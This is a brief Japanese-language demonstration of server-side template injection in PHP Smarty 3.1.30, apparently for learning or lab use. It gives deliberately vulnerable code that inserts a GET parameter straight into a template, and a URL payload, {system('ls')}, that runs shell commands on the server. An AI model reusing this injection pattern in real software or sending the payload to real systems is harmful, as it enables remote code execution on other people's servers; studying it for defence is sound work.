# サーバーサイドテンプレートインジェクション

## 脆弱なソースコード　（php smarty 3.1.30）

```
<?php

require 'smarty-3.1.30/libs/Smarty.class.php';

$smarty = new Smarty;
$smarty->debugging = false;


$smarty->assign('foo','value');
$name ="";
if($_GET["name"]){
    $name =$_GET["name"];
}
$template_string = '<!DOCTYPE html><html><body>
    <form action="" method="get">
        First name:<br>
    <input type="text" name="name" value="">
    <input type="submit" value="Submit">
    </form><h2>Hello'.$name.'</h2></body></html>';
$smarty->display('string:'.$template_string); 

```

## 攻撃する方法

`http://localhost:8020/smarty-ssti/?name={system(%27ls%27)}`

